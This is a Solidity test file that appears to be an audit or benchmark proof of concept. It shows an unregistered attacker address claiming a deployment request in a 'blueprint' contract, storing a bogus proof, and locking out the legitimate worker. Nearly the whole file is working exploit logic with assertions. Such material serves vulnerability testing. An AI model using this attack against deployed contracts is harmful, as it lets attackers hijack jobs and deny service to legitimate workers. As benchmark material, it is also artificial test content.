// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address attacker = address(0xBEEF);

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(bytes("worker-key"));

        // First request: legitimate worker claims successfully before the attack.
        bytes32 project1 = bytes32(uint256(0x1001));
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(
            project1, "proposal-one", "https://server.example"
        );
        bytes memory claim1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", project1, req1
        );
        vm.startPrank(worker);
        bool okBefore = _probe("workerClaim", address(blueprint), claim1);
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Second request: unregistered attacker claims it and submits a bogus proof.
        bytes32 project2 = bytes32(uint256(0x1002));
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(
            project2, "proposal-two", "https://server.example"
        );
        vm.startPrank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(project2, req2);
        assertTrue(accepted, "attacker claim failed");
        blueprint.submitProofOfDeployment(project2, req2, "bogus proof");
        vm.stopPrank();
        assertEq(blueprint.getDeploymentProof(req2), "bogus proof", "bogus proof not stored");

        // Legitimate worker can no longer claim the second request.
        bytes memory claim2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", project2, req2
        );
        vm.startPrank(worker);
        bool okAfter = _probe("workerClaim", address(blueprint), claim2);
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker still able to claim after attack");
    }
}
